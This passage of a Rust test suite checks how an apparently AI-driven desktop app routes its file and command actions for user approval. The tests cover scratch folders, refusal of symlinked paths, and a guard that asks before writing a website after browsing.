            assert_eq!(mode & 0o777, 0o700);
        }
        // Without `create`, a missing folder is an error, never created.
        let other = base
            .join("helmcode-desktop")
            .join("s")
            .join("conversation-2");
        assert!(verified_scratch_dir(&base, &other, false).is_err());
        assert!(!other.exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_symlinked_temp_folder_level_is_refused() {
        let (base, _guard) = tempdir();
        let (victim, _guard2) = tempdir();
        let root = base.join("helmcode-desktop");
        fs::create_dir(&root).expect("root");
        // Another user swapped the session folder for a link elsewhere.
        std::os::unix::fs::symlink(&victim, root.join("s")).expect("link");
        let leaf = root.join("s").join("conversation-1");
        let err = verified_scratch_dir(&base, &leaf, true).expect_err("refused");
        assert_eq!(err.kind, "scope");
        assert!(
            !victim.join("conversation-1").exists(),
            "nothing created through the link"
        );
        // A symlinked leaf is refused too.
        fs::remove_file(root.join("s")).expect("unlink");
        fs::create_dir(root.join("s")).expect("session");
        std::os::unix::fs::symlink(&victim, &leaf).expect("leaf link");
        assert_eq!(
            verified_scratch_dir(&base, &leaf, false)
                .expect_err("refused")
                .kind,
            "scope"
        );
        // And the approval routing never builds a temp grant from it.
        let st = state_with_scratch(&base);
        assert!(verified_scratch_dir(&st.scratch_base, &st.scratch_dir(1), false).is_err());
    }

    #[test]
    fn a_move_from_a_selected_folder_into_the_temp_folder_is_never_auto_approved() {
        let TwoFolders {
            dir,
            a,
            st,
            _guards,
            ..
        } = two_folder_layout();
        // g1 (a) asks; with folders selected the temp folder is not part of
        // the workspace, so a move there is refused outright rather than
        // inheriting the temp folder's no-prompt mode.
        st.set_conversation_scope(1, Some(vec!["g1".into()]));
        fs::write(a.join("nota.md"), "x").expect("seed");
        let scratch = ensure_scratch_dir(&st, 1).expect("scratch");
        let action = ToolAction::MovePath {
            from: path_str(&a.join("nota.md")),
            to: path_str(&scratch.join("nota.md")),
            overwrite: false,
        };
        let err = propose(&dir, &st, "nan", Some(1), &action).expect_err("outside");
        assert_eq!(err.kind, "escape");
        assert!(a.join("nota.md").exists());
    }

    #[test]
    fn an_asking_folder_that_covers_the_temp_folder_still_asks() {
        let TwoFolders {
            dir, st, _guards, ..
        } = two_folder_layout();
        let scratch = ensure_scratch_dir(&st, 1).expect("scratch");
        // The user shared a folder (in ask) that contains the temp folder.
        let mut store = grants::load_or_seed(&dir).expect("load");
        store
            .add_grant("g3".into(), "nan", canon(&st.scratch_base), "t".into())
            .expect("add");
        grants::save(&dir, &store).expect("save");
        let approver = FakeApprover::answering(true);
        let action = ToolAction::WriteFile {
            path: path_str(&scratch.join("a.css")),
            content: "body{}".into(),
        };
        let proposal = propose(&dir, &st, "nan", Some(1), &action).expect("proposed");
        let route =
            tauri::async_runtime::block_on(approve_proposal(&dir, &st, &approver, &proposal))
                .expect("approved");
        assert_eq!(route, ApprovalRoute::Inline, "the covering ask grant wins");
    }

    #[test]
    fn temp_folder_file_actions_never_prompt_and_commands_inherit_the_selection() {
        let scratch = PathBuf::from("/tmp/scratch");
        let write = ToolAction::WriteFile {
            path: path_str(&scratch.join("a.css")),
            content: String::new(),
        };
        let command = ToolAction::RunCommand {
            cmd: "ls".into(),
            cwd_in_grant: path_str(&scratch),
        };
        for inherited in [ApprovalMode::Ask, ApprovalMode::Allow] {
            assert_eq!(scratch_grant_mode(&write, inherited), ApprovalMode::Allow);
            assert_eq!(scratch_grant_mode(&command, inherited), inherited);
        }
    }

    #[test]
    fn the_temp_folder_writes_without_a_prompt_even_when_a_selected_folder_asks() {
        let TwoFolders {
            dir, st, _guards, ..
        } = two_folder_layout();
        let mut store = grants::load_or_seed(&dir).expect("load");
        store.set_run_command_enabled(true);
        grants::save(&dir, &store).expect("save");
        // Every selected folder asks.
        st.set_conversation_scope(1, Some(vec!["g1".into()]));
        let approver = FakeApprover::answering(true);
        write_site((&dir, &st), &approver);
        assert_eq!(approver.prompts(), (0, 0));
        // Mixed selection: files still go through without a prompt.
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        st.set_conversation_scope(1, Some(vec!["g1".into(), "g2".into()]));
        write_site((&dir, &st), &approver);
        assert_eq!(
            approve_in_scratch(&dir, &st, &approver, &scratch_write(&st)),
            ApprovalRoute::Auto
        );
        assert_eq!(approver.prompts(), (0, 0));
        // A command in the temp folder follows the strictest selected folder.
        let command = ToolAction::RunCommand {
            cmd: "ls".into(),
            cwd_in_grant: path_str(&st.scratch_dir(1)),
        };
        assert_eq!(
            approve_in_scratch(&dir, &st, &approver, &command),
            ApprovalRoute::Inline
        );
    }

    #[test]
    fn the_temp_folder_writes_without_a_scope_or_with_nothing_selected() {
        let TwoFolders {
            dir, st, _guards, ..
        } = two_folder_layout();
        let mut store = grants::load_or_seed(&dir).expect("load");
        store.set_run_command_enabled(true);
        grants::save(&dir, &store).expect("save");
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        set_grant_mode(&dir, "g2", ApprovalMode::Allow);
        let approver = FakeApprover::answering(true);
        // No scope (legacy): files in the temp folder need no prompt.
        write_site((&dir, &st), &approver);
        assert_eq!(approver.prompts(), (0, 0));
        // Empty selection: files still go through; a command there (the
        // one production case where run_command runs in the temp folder)
        // keeps asking, since no selected folder says otherwise.
        st.set_conversation_scope(1, Some(Vec::new()));
        write_site((&dir, &st), &approver);
        assert_eq!(approver.prompts(), (0, 0));
        let command = ToolAction::RunCommand {
            cmd: "ls".into(),
            cwd_in_grant: path_str(&st.scratch_dir(1)),
        };
        let proposal = propose(&dir, &st, "nan", Some(1), &command).expect("proposed");
        let route =
            tauri::async_runtime::block_on(approve_proposal(&dir, &st, &approver, &proposal))
                .expect("approved");
        assert_eq!(route, ApprovalRoute::Inline);
        assert_eq!(approver.prompts(), (0, 1));
    }

    #[test]
    fn a_temp_folder_website_after_browsing_follows_the_browser_setting() {
        let TwoFolders {
            dir, st, _guards, ..
        } = two_folder_layout();
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        st.set_conversation_scope(1, Some(vec!["g1".into()]));
        st.mark_browsed(1);
        // Browser in allow (the default): the guard is off.
        let approver = FakeApprover::answering(true);
        write_site((&dir, &st), &approver);
        assert_eq!(approver.prompts(), (0, 0));
        // Browser in ask: a website written after browsing asks inline, and
        // the card says why.
        browser_asks(&dir);
        write_site((&dir, &st), &approver);
        assert_eq!(approver.prompts(), (0, 1));
        let card = approver.inline_calls.lock().expect("lock")[0].clone();
        assert_eq!(card.action, "write_website");
        assert!(card.after_browsing, "asked because of the browsing guard");
    }

    #[test]
    fn selecting_a_folder_removes_the_session_temp_folder() {
        let TwoFolders {
            dir,
            b,
            st,
            _guards,
            ..
        } = two_folder_layout();
        st.set_conversation_scope(3, Some(vec!["g2".into()]));
        let ws = workspace_for_conversation_in(&dir, &st, "nan", 3).expect("workspace");
        assert_eq!(ws.scratch, None);
        assert_eq!(ws.roots, vec![b]);
        // A temp-folder path is refused once a real folder is selected.
        let err = propose(
            &dir,
            &st,
            "nan",
            Some(3),
            &ToolAction::WriteFile {
                path: path_str(&st.scratch_dir(3).join("x.md")),
                content: "x".into(),
            },
        )
        .expect_err("temp folder not offered");
        assert_eq!(err.kind, "escape");
    }

    #[test]
    fn computer_wide_conversations_are_unaffected_by_an_empty_selection() {
        let (home, dir, _guard) = computer_wide_layout();
        let (scratch_base, _gs) = tempdir();
        let st = ToolsState {
            scratch_base,
            ..ToolsState::default()
        };
        st.set_conversation_scope(9, Some(Vec::new()));
        let ws = workspace_for_conversation_in(&dir, &st, "nan", 9).expect("workspace");
        assert!(ws.computer_wide);
        assert_eq!(ws.scratch, None, "no temp folder under computer-wide");
        assert_eq!(ws.roots, vec![home]);
    }

    #[test]
    fn a_native_decision_is_reported_to_the_approver() {
        struct Recording(Mutex<Vec<(Option<i64>, bool)>>);
        impl Approver for Recording {
            async fn native(&self, _t: String, _x: String) -> bool {
                true
            }
            async fn inline(&self, _r: ApprovalRequest) -> bool {
                false
            }
            fn native_decided(&self, request: &ApprovalRequest, granted: bool) {
                assert!(!request.after_browsing, "a plain computer-wide ask");
                self.0
                    .lock()
                    .expect("lock")
                    .push((request.conversation_id, granted));
            }
        }
        let (home, app_data, _guard) = computer_wide_layout();
        let st = state();
        fs::write(home.join("nota.txt"), "x").expect("seed");
        let proposal = propose(
            &app_data,
            &st,
            "nan",
            Some(4),
            &ToolAction::ReadFile {
                path: path_str(&home.join("nota.txt")),
            },
        )
        .expect("proposed");
        let approver = Recording(Mutex::new(Vec::new()));
        let route =
            tauri::async_runtime::block_on(approve_proposal(&app_data, &st, &approver, &proposal))
                .expect("approved");
        assert_eq!(route, ApprovalRoute::Native);
        assert_eq!(*approver.0.lock().expect("lock"), vec![(Some(4), true)]);
    }

    #[test]
    fn a_native_decision_says_when_only_the_browsing_guard_asked() {
        struct Recording(Mutex<Vec<bool>>);
        impl Approver for Recording {
            async fn native(&self, _t: String, _x: String) -> bool {
                true
            }
            async fn inline(&self, _r: ApprovalRequest) -> bool {
                false
            }
            fn native_decided(&self, request: &ApprovalRequest, _granted: bool) {
                self.0.lock().expect("lock").push(request.after_browsing);
            }
        }
        let (home, app_data, _guard) = computer_wide_layout();
        set_grant_mode(&app_data, "cw", ApprovalMode::Allow);
        let st = state();
        browser_asks(&app_data);
        st.mark_browsed(4);
        let proposal = propose(
            &app_data,
            &st,
            "nan",
            Some(4),
            &ToolAction::WriteFile {
                path: path_str(&home.join("nota.txt")),
                content: "x".into(),
            },
        )
        .expect("proposed");
        let approver = Recording(Mutex::new(Vec::new()));
        let route =
            tauri::async_runtime::block_on(approve_proposal(&app_data, &st, &approver, &proposal))
                .expect("approved");
        assert_eq!(
            route,
            ApprovalRoute::Native,
            "computer-wide keeps the native dialog"
        );
        assert_eq!(*approver.0.lock().expect("lock"), vec![true]);
    }
}
